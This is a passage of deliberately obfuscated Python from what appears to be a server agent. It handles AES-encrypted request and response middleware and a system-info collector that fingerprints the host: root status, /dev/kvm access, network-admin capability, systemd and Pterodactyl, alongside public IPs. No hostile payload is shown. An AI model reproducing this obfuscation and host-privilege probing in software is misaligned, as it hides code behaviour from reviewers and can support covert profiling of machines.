                return JSONResponse(status_code=status.HTTP_401_UNAUTHORIZED, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0053\\u0069\\u0067\\u006e\\u0061\\u0074\\u0075\\u0072\\u0065\\u0020\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(str(e))})
        O0_var_227 = None
        if O0_var_209.get(codecs.decode('\\u0078\\u002d\\u0061\\u0065\\u0073\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape')) == codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape'):
            if request.state.is_authenticated:
                if O0_var_220:
                    try:
                        O0_var_228 = O0_var_220.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                        O0_var_229 = CryptoManager.decrypt_data(O0_var_228, Config._raw_key)
                        if Config.DEBUG:
                            Logger.debug(codecs.decode('\\u0020\\u005b\\u0041\\u0045\\u0053\\u0020\\u0044\\u0065\\u0063\\u0072\\u0079\\u0070\\u0074\\u005d\\u0020\\u0053\\u0075\\u0063\\u0063\\u0065\\u0073\\u0073\\u003a\\u0020', 'unicode_escape') + str(O0_var_229[:100]) + codecs.decode('\\u002e\\u002e\\u002e', 'unicode_escape'))
                        json.loads(O0_var_229)
                        O0_var_227 = O0_var_229.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                        request._body = O0_var_227
                    except Exception as e:
                        Logger.error(codecs.decode('\\U0001f4a5\\u0020\\u005b\\u0041\\u0045\\u0053\\u0020\\u0044\\u0065\\u0063\\u0072\\u0079\\u0070\\u0074\\u005d\\u0020\\u0046\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(str(e)))
                        return JSONResponse(status_code=status.HTTP_400_BAD_REQUEST, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0041\\u0045\\u0053\\u0020\\u0044\\u0065\\u0063\\u0072\\u0079\\u0070\\u0074\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020', 'unicode_escape') + str(str(e))})
            else:
                return JSONResponse(status_code=status.HTTP_403_FORBIDDEN, content={codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'): codecs.decode('\\u0044\\u0065\\u0063\\u0072\\u0079\\u0070\\u0074\\u0069\\u006f\\u006e\\u0020\\u0072\\u0065\\u006a\\u0065\\u0063\\u0074\\u0065\\u0064\\u0020\\u0066\\u006f\\u0072\\u0020\\u0075\\u006e\\u0061\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065\\u0064\\u0020\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074\\u0073', 'unicode_escape')})
        O0_var_230 = False

        async def wrapped_receive():
            nonlocal O0_var_230
            if O0_var_227 is not None:
                if not O0_var_230:
                    O0_var_230 = True
                    return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): O0_var_227, codecs.decode('\\u006d\\u006f\\u0072\\u0065\\u005f\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): False}
                else:
                    return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): b'', codecs.decode('\\u006d\\u006f\\u0072\\u0065\\u005f\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): False}
            else:
                if not O0_var_230:
                    O0_var_230 = True
                    return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): O0_var_220, codecs.decode('\\u006d\\u006f\\u0072\\u0065\\u005f\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): False}
                return {codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u002e\\u0072\\u0065\\u0071\\u0075\\u0065\\u0073\\u0074', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): b'', codecs.decode('\\u006d\\u006f\\u0072\\u0065\\u005f\\u0062\\u006f\\u0064\\u0079', 'unicode_escape'): False}
        request._receive = wrapped_receive
        try:
            response = await O0_var_208(request)
        except Exception as exc:
            raise exc
        if O0_var_210.startswith(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0070\\u0072\\u006f\\u0078\\u0079\\u002f', 'unicode_escape')):
            return response
        if response.headers.get(codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')).startswith(codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u002f\\u006a\\u0073\\u006f\\u006e', 'unicode_escape')):
            O0_var_231 = []
            async for O0_var_232 in response.body_iterator:
                O0_var_231.append(O0_var_232)
            O0_var_233 = b''.join(O0_var_231)
            try:
                if getattr(request.state, codecs.decode('\\u0069\\u0073\\u005f\\u0061\\u0075\\u0074\\u0068\\u0065\\u006e\\u0074\\u0069\\u0063\\u0061\\u0074\\u0065\\u0064', 'unicode_escape'), False):
                    if O0_var_210 == codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0062\\u0061\\u0073\\u0065\\u0069\\u006e\\u0066\\u006f', 'unicode_escape') or Config.DEBUG:
                        O0_var_234 = json.loads(O0_var_233.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')))
                        O0_var_235 = crypto.ecies_pubkey
                        if getattr(request.state, codecs.decode('\\u006b\\u0065\\u0079\\u005f\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065', 'unicode_escape'), codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0069\\u0063', 'unicode_escape')) == codecs.decode('\\u0074\\u0065\\u006d\\u0070', 'unicode_escape'):
                            O0_var_216 = getattr(request.app.state, codecs.decode('\\u0074\\u0065\\u006d\\u0070\\u005f\\u006b\\u0065\\u0079\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
                            if O0_var_216 is not None:
                                O0_var_235 = O0_var_216.get_active_ecies_pub() or O0_var_235
                        O0_var_236 = crypto.encrypt_response(O0_var_234, O0_var_235)
                        O0_var_237 = O0_var_236.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                        if not Config.DEBUG:
                            response.headers[codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape')] = codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape')
                            response.headers[codecs.decode('\\u0078\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u002d\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')] = Config.AGENT_VERSION
                    else:
                        O0_var_237 = CryptoManager.encrypt_data(O0_var_233, Config._raw_key).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                        response.headers[codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape')] = codecs.decode('\\u0074\\u0072\\u0075\\u0065', 'unicode_escape')
                        response.headers[codecs.decode('\\u0078\\u002d\\u0061\\u0067\\u0065\\u006e\\u0074\\u002d\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')] = Config.AGENT_VERSION
                else:
                    O0_var_237 = O0_var_233
                    if codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape') in response.headers:
                        del response.headers[codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape')]
                response.body_iterator = self._async_iter([O0_var_237])
                response.headers[codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] = str(len(O0_var_237))
            except (json.JSONDecodeError, UnicodeDecodeError):
                response.body_iterator = self._async_iter(O0_var_231)
        return response

    @staticmethod
    async def _async_iter(items):
        for O0_var_238 in items:
            yield O0_var_238
MARKS_PROC_ROOT = codecs.decode('\\u002f\\u0070\\u0072\\u006f\\u0063', 'unicode_escape')
MARKS_DEV_ROOT = codecs.decode('\\u002f\\u0064\\u0065\\u0076', 'unicode_escape')
MARKS_ETC_ROOT = codecs.decode('\\u002f\\u0065\\u0074\\u0063', 'unicode_escape')
MARKS_RUN_ROOT = codecs.decode('\\u002f\\u0072\\u0075\\u006e', 'unicode_escape')
MARKS_ROOT = codecs.decode('\\u002f', 'unicode_escape')
_MARKS_READ_LIMIT = 1024 * 1024
_MARKS_CHUNK = 8192
_UUID_RE = re.compile(codecs.decode('\\u005e\\u005b\\u0030\\u002d\\u0039\\u0061\\u002d\\u0066\\u005d\\u007b\\u0038\\u007d\\u002d\\u005b\\u0030\\u002d\\u0039\\u0061\\u002d\\u0066\\u005d\\u007b\\u0034\\u007d\\u002d\\u005b\\u0030\\u002d\\u0039\\u0061\\u002d\\u0066\\u005d\\u007b\\u0034\\u007d\\u002d\\u005b\\u0030\\u002d\\u0039\\u0061\\u002d\\u0066\\u005d\\u007b\\u0034\\u007d\\u002d\\u005b\\u0030\\u002d\\u0039\\u0061\\u002d\\u0066\\u005d\\u007b\\u0031\\u0032\\u007d\\u0024', 'unicode_escape'))

def _marks_read_text(path: str, limit: int=_MARKS_READ_LIMIT) -> Optional[str]:
    try:
        with open(path, codecs.decode('\\u0072\\u0062', 'unicode_escape')) as O0_var_239:
            return O0_var_239.read(limit).decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'), errors=codecs.decode('\\u0069\\u0067\\u006e\\u006f\\u0072\\u0065', 'unicode_escape'))
    except Exception:
        return None

def _marks_file_contains(path: str, O0_var_240: bytes, limit: int=_MARKS_READ_LIMIT, O0_var_241: int=_MARKS_CHUNK) -> bool:
    O0_var_242 = max(0, len(O0_var_240) - 1)
    try:
        with open(path, codecs.decode('\\u0072\\u0062', 'unicode_escape')) as O0_var_243:
            O0_var_244 = b''
            O0_var_245 = limit
            while O0_var_245 > 0:
                O0_var_246 = O0_var_243.read(min(O0_var_241, O0_var_245))
                if not O0_var_246:
                    break
                O0_var_245 -= len(O0_var_246)
                if O0_var_240 in O0_var_244 + O0_var_246:
                    return True
                O0_var_244 = (O0_var_244 + O0_var_246)[-O0_var_242:] if O0_var_242 else b''
    except Exception:
        return False
    return False

def _marks_char_device_rw(path: str, O0_var_247: int, O0_var_248: int) -> bool:
    try:
        O0_var_249 = os.stat(path)
    except OSError:
        return False
    if not stat.S_ISCHR(O0_var_249.st_mode):
        return False
    try:
        if os.major(O0_var_249.st_rdev) != O0_var_247 or os.minor(O0_var_249.st_rdev) != O0_var_248:
            return False
    except Exception:
        return False
    try:
        O0_var_250 = os.open(path, os.O_RDWR)
        try:
            return True
        finally:
            os.close(O0_var_250)
    except OSError:
        return False

def _marks_cap_eff_bit(O0_var_251: int) -> bool:
    O0_var_252 = _marks_read_text(os.path.join(MARKS_PROC_ROOT, codecs.decode('\\u0073\\u0065\\u006c\\u0066', 'unicode_escape'), codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape')))
    if not O0_var_252:
        return False
    for O0_var_253 in O0_var_252.splitlines():
        if O0_var_253.startswith(codecs.decode('\\u0043\\u0061\\u0070\\u0045\\u0066\\u0066\\u003a', 'unicode_escape')):
            try:
                return bool(int(O0_var_253.split()[1], 16) >> O0_var_251 & 1)
            except (IndexError, ValueError):
                return False
    return False

def _marks_executable(path: str) -> bool:
    try:
        O0_var_254 = os.stat(path)
    except OSError:
        return False
    return stat.S_ISREG(O0_var_254.st_mode) and bool(O0_var_254.st_mode & 73)

def _marks_systemctl_locatable() -> bool:
    for O0_var_255 in (codecs.decode('\\u0075\\u0073\\u0072\\u002f\\u0062\\u0069\\u006e\\u002f\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0063\\u0074\\u006c', 'unicode_escape'), codecs.decode('\\u0062\\u0069\\u006e\\u002f\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0063\\u0074\\u006c', 'unicode_escape'), codecs.decode('\\u0075\\u0073\\u0072\\u002f\\u006c\\u006f\\u0063\\u0061\\u006c\\u002f\\u0062\\u0069\\u006e\\u002f\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0063\\u0074\\u006c', 'unicode_escape')):
        if _marks_executable(os.path.join(MARKS_ROOT, O0_var_255)):
            return True
    for O0_var_256 in os.environ.get(codecs.decode('\\u0050\\u0041\\u0054\\u0048', 'unicode_escape'), codecs.decode('', 'unicode_escape')).split(os.pathsep):
        if not O0_var_256:
            continue
        if _marks_executable(os.path.join(O0_var_256, codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0063\\u0074\\u006c', 'unicode_escape'))):
            return True
    return False

class SystemInfoCollector:
    codecs.decode('\\u7cfb\\u7edf\\u4fe1\\u606f\\u6536\\u96c6\\u5668\\u0020\\u0028\\u5df2\\u4fee\\u590d\\u8de8\\u8bf7\\u6c42\\u5b9e\\u4f8b\\u5316\\u751f\\u547d\\u5468\\u671f\\u5bfc\\u81f4\\u7684\\u0020\\u0030\\u0025\\u0020\\u72b6\\u6001\\u0020\\u0042\\u0075\\u0067\\u0029', 'unicode_escape')
    _last_cpu_times = None
    _last_network_stats = {codecs.decode('\\u0072\\u0078', 'unicode_escape'): 0, codecs.decode('\\u0074\\u0078', 'unicode_escape'): 0}
    _total_network_up = 0
    _total_network_down = 0
    _last_network_time = time.time()
    _cpu_init_lock = asyncio.Lock()

    def __init__(self):
        pass

    async def get_basic_info(self) -> Dict[str, Any]:
        O0_var_257 = self.collect_p_fields()
        O0_var_258 = await self.collect_local_fields(O0_var_257[codecs.decode('\\u0076\\u0069\\u0072\\u0074\\u0075\\u0061\\u006c\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape')])
        O0_var_259 = await self.collect_net_fields()
        O0_var_260 = self.assemble_base_info(O0_var_257, O0_var_258, O0_var_259)
        Logger.debug(codecs.decode('\\u57fa\\u7840\\u4fe1\\u606f\\u6570\\u636e\\u003a\\u0020', 'unicode_escape') + str(json.dumps(O0_var_260, indent=2)), 11)
        return O0_var_260

    @staticmethod
    def assemble_base_info(p_fields: Dict[str, Any], local_fields: Dict[str, Any], net_fields: Dict[str, Any]) -> Dict[str, Any]:
        return {codecs.decode('\\u0061\\u0072\\u0063\\u0068', 'unicode_escape'): p_fields.get(codecs.decode('\\u0061\\u0072\\u0063\\u0068', 'unicode_escape'), codecs.decode('', 'unicode_escape')), codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u0063\\u006f\\u0072\\u0065\\u0073', 'unicode_escape'): p_fields.get(codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u0063\\u006f\\u0072\\u0065\\u0073', 'unicode_escape'), 0), codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): p_fields.get(codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), codecs.decode('\\u0064\\u0069\\u0073\\u006b\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): local_fields.get(codecs.decode('\\u0064\\u0069\\u0073\\u006b\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'), 0), codecs.decode('\\u0067\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): p_fields.get(codecs.decode('\\u0067\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), codecs.decode('\\u0069\\u0070\\u0076\\u0034', 'unicode_escape'): net_fields.get(codecs.decode('\\u0069\\u0070\\u0076\\u0034', 'unicode_escape')), codecs.decode('\\u0069\\u0070\\u0076\\u0036', 'unicode_escape'): net_fields.get(codecs.decode('\\u0069\\u0070\\u0076\\u0036', 'unicode_escape')), codecs.decode('\\u006d\\u0065\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): local_fields.get(codecs.decode('\\u006d\\u0065\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'), 0), codecs.decode('\\u006f\\u0073', 'unicode_escape'): p_fields.get(codecs.decode('\\u006f\\u0073', 'unicode_escape'), codecs.decode('', 'unicode_escape')), codecs.decode('\\u006b\\u0065\\u0072\\u006e\\u0065\\u006c\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): p_fields.get(codecs.decode('\\u006b\\u0065\\u0072\\u006e\\u0065\\u006c\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): local_fields.get(codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'), 0), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): p_fields.get(codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'), Config.AGENT_VERSION), codecs.decode('\\u0076\\u0069\\u0072\\u0074\\u0075\\u0061\\u006c\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): p_fields.get(codecs.decode('\\u0076\\u0069\\u0072\\u0074\\u0075\\u0061\\u006c\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073', 'unicode_escape'): list(p_fields.get(codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073', 'unicode_escape')) or [])}

    @staticmethod
    def p_fallback_fields() -> Dict[str, Any]:
        return {codecs.decode('\\u0061\\u0072\\u0063\\u0068', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u0063\\u006f\\u0072\\u0065\\u0073', 'unicode_escape'): 0, codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u0067\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u006f\\u0073', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u006b\\u0065\\u0072\\u006e\\u0065\\u006c\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): Config.AGENT_VERSION, codecs.decode('\\u0076\\u0069\\u0072\\u0074\\u0075\\u0061\\u006c\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073', 'unicode_escape'): []}

    @staticmethod
    def local_fallback_fields() -> Dict[str, Any]:
        return {codecs.decode('\\u0064\\u0069\\u0073\\u006b\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0, codecs.decode('\\u006d\\u0065\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0, codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): 0}

    @staticmethod
    def net_fallback_fields() -> Dict[str, Any]:
        return {codecs.decode('\\u0069\\u0070\\u0076\\u0034', 'unicode_escape'): None, codecs.decode('\\u0069\\u0070\\u0076\\u0036', 'unicode_escape'): None}

    def collect_p_fields(self) -> Dict[str, Any]:
        O0_var_261 = self._safe_p(self._get_linux_distribution, {codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape'), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape')})
        O0_var_262 = str(O0_var_261['name']) + codecs.decode('\\u0020', 'unicode_escape') + str(O0_var_261['version']) if O0_var_261.get(codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')) != codecs.decode('\\u0055\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e', 'unicode_escape') else self._safe_p(platform.system, codecs.decode('', 'unicode_escape'))
        return {codecs.decode('\\u0061\\u0072\\u0063\\u0068', 'unicode_escape'): self._safe_p(platform.machine, codecs.decode('', 'unicode_escape')), codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u0063\\u006f\\u0072\\u0065\\u0073', 'unicode_escape'): self._safe_p(lambda: psutil.cpu_count() or 0, 0), codecs.decode('\\u0063\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): self._safe_p(self._get_cpu_name, codecs.decode('', 'unicode_escape')), codecs.decode('\\u0067\\u0070\\u0075\\u005f\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): codecs.decode('', 'unicode_escape'), codecs.decode('\\u006f\\u0073', 'unicode_escape'): O0_var_262, codecs.decode('\\u006b\\u0065\\u0072\\u006e\\u0065\\u006c\\u005f\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): self._safe_p(platform.release, codecs.decode('', 'unicode_escape')), codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): Config.AGENT_VERSION, codecs.decode('\\u0076\\u0069\\u0072\\u0074\\u0075\\u0061\\u006c\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'): self._safe_p(self._get_virtualization, codecs.decode('', 'unicode_escape')), codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073', 'unicode_escape'): self._safe_p(self._detect_marks, [])}

    async def collect_local_fields(self, O0_var_263: str) -> Dict[str, Any]:
        O0_var_264 = 0
        try:
            O0_var_265 = await self._get_disk_info(O0_var_263)
            O0_var_264 = int(O0_var_265.get(codecs.decode('\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'), 0))
        except Exception as e:
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u78c1\\u76d8\\u603b\\u5bb9\\u91cf\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e), 15)
        return {codecs.decode('\\u0064\\u0069\\u0073\\u006b\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): O0_var_264, codecs.decode('\\u006d\\u0065\\u006d\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): self._safe_p(self._get_container_mem_limit, 0), codecs.decode('\\u0073\\u0077\\u0061\\u0070\\u005f\\u0074\\u006f\\u0074\\u0061\\u006c', 'unicode_escape'): self._safe_p(lambda: psutil.swap_memory().total, 0)}

    async def collect_net_fields(self) -> Dict[str, Any]:
        O0_var_266, O0_var_267 = await asyncio.gather(self._get_public_ip_v4(), self._get_public_ip_v6(), return_exceptions=True)
        if isinstance(O0_var_266, Exception):
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u0020\\u0049\\u0050\\u0076\\u0034\\u0020\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(O0_var_266), 11)
            O0_var_266 = None
        if isinstance(O0_var_267, Exception):
            Logger.debug(codecs.decode('\\u83b7\\u53d6\\u0020\\u0049\\u0050\\u0076\\u0036\\u0020\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(O0_var_267), 11)
            O0_var_267 = None
        return {codecs.decode('\\u0069\\u0070\\u0076\\u0034', 'unicode_escape'): O0_var_266 if isinstance(O0_var_266, str) else None, codecs.decode('\\u0069\\u0070\\u0076\\u0036', 'unicode_escape'): O0_var_267 if isinstance(O0_var_267, str) else None}

    @staticmethod
    def _safe_p(func, fallback):
        try:
            return func()
        except Exception as e:
            Logger.debug(codecs.decode('\\u7cfb\\u7edf\\u4fe1\\u606f\\u5b57\\u6bb5\\u63a2\\u6d4b\\u5931\\u8d25\\u0028\\u975e\\u81f4\\u547d\\u0029\\u003a\\u0020', 'unicode_escape') + str(e), 11)
            return fallback

    def _detect_marks(self) -> List[str]:
        O0_var_268: List[str] = []
        if platform.system() == codecs.decode('\\u004c\\u0069\\u006e\\u0075\\u0078', 'unicode_escape'):
            for O0_var_269, O0_var_270 in ((codecs.decode('\\u0072\\u006f\\u006f\\u0074', 'unicode_escape'), self._mark_root), (codecs.decode('\\u006b\\u0076\\u006d', 'unicode_escape'), self._mark_kvm), (codecs.decode('\\u0070\\u0074\\u0065\\u0072\\u006f\\u0064\\u0061\\u0063\\u0074\\u0079\\u006c', 'unicode_escape'), self._mark_pterodactyl), (codecs.decode('\\u0073\\u0079\\u0073\\u0074\\u0065\\u006d\\u0064', 'unicode_escape'), self._mark_systemd), (codecs.decode('\\u0066\\u0075\\u0073\\u0065', 'unicode_escape'), self._mark_fuse), (codecs.decode('\\u006e\\u0065\\u0074\\u0061\\u0064\\u006d\\u0069\\u006e', 'unicode_escape'), self._mark_netadmin)):
                try:
                    if O0_var_270():
                        O0_var_268.append(O0_var_269)
                except Exception as e:
                    Logger.debug(codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073\\u0020\\u63a2\\u6d4b\\u5931\\u8d25\\u0020\\u005b', 'unicode_escape') + str(O0_var_269) + codecs.decode('\\u005d\\u003a\\u0020', 'unicode_escape') + str(e), 11)
        for O0_var_269, O0_var_270 in ((codecs.decode('\\u006b\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), self._mark_kstore), (codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065\\u0031', 'unicode_escape'), self._mark_kmode1), (codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065\\u0032', 'unicode_escape'), self._mark_kmode2), (codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065\\u0033', 'unicode_escape'), self._mark_kmode3)):
            try:
                if O0_var_270():
                    O0_var_268.append(O0_var_269)
            except Exception as e:
                Logger.debug(codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073\\u0020\\u63a2\\u6d4b\\u5931\\u8d25\\u0020\\u005b', 'unicode_escape') + str(O0_var_269) + codecs.decode('\\u005d\\u003a\\u0020', 'unicode_escape') + str(e), 11)
        Logger.debug(codecs.decode('\\u006d\\u0061\\u0072\\u006b\\u0073\\u0020\\u547d\\u4e2d\\u003a\\u0020', 'unicode_escape') + str(','.join(O0_var_268) if O0_var_268 else '(none)'), 11)
        return O0_var_268

    def _mark_kstore(self) -> bool:
        return TaskStore.is_env_enabled()

    def _mark_kmode1(self) -> bool:
        return Config.KMODE == codecs.decode('\\u0031', 'unicode_escape')

    def _mark_kmode2(self) -> bool:
        return Config.KMODE == codecs.decode('\\u0032', 'unicode_escape')

    def _mark_kmode3(self) -> bool:
        return Config.KMODE == codecs.decode('\\u0033', 'unicode_escape')

    def _mark_root(self) -> bool:
        O0_var_271 = getattr(os, codecs.decode('\\u0067\\u0065\\u0074\\u0065\\u0075\\u0069\\u0064', 'unicode_escape'), None)
        O0_var_272 = getattr(os, codecs.decode('\\u0067\\u0065\\u0074\\u0065\\u0067\\u0069\\u0064', 'unicode_escape'), None)
        if O0_var_271 is None or O0_var_272 is None:
            return False
        return O0_var_271() == 0 and O0_var_272() == 0

    def _mark_kvm(self) -> bool:
        return _marks_char_device_rw(os.path.join(MARKS_DEV_ROOT, codecs.decode('\\u006b\\u0076\\u006d', 'unicode_escape')), 10, 232)

    def _mark_pterodactyl(self) -> bool:
